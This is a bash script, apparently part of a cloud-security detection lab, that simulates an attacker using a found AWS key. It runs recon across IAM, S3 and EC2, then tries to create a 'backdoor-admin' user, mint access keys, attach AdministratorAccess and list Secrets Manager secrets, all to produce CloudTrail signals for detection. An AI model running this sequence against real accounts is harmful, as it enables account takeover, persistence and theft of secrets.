#!/usr/bin/env bash
# Step 3b: what an attacker typically does in the first minutes with a found key:
# whoami, enumerate, try to escalate and persist. Several calls fail on purpose.
# Failed calls (AccessDenied) are some of the best detection signals.
source "$(dirname "$0")/common.sh"
atk() { echo "+ aws $*"; aws --profile "$ATTACKER_PROFILE" "$@" >/dev/null 2>&1 && echo "  allowed" || echo "  denied"; }
say "Recon"
atk sts get-caller-identity
atk iam list-users
atk s3api list-buckets
atk ec2 describe-regions
for r in us-east-1 us-west-2 eu-west-1 ap-southeast-1; do atk ec2 describe-instances --region "$r"; done
say "Privilege escalation / persistence attempts (expected to be denied)"
atk iam list-attached-user-policies --user-name "$VICTIM_USER"
atk iam create-user --user-name backdoor-admin
atk iam create-access-key --user-name "$VICTIM_USER"
atk iam attach-user-policy --user-name "$VICTIM_USER" --policy-arn arn:aws:iam::aws:policy/AdministratorAccess
atk secretsmanager list-secrets
atk ec2 run-instances --image-id ami-00000000000000000 --instance-type t2.micro --dry-run
echo; echo "Wait ~15 minutes, then run scripts/04_event_history.sh and the Athena queries in queries/."
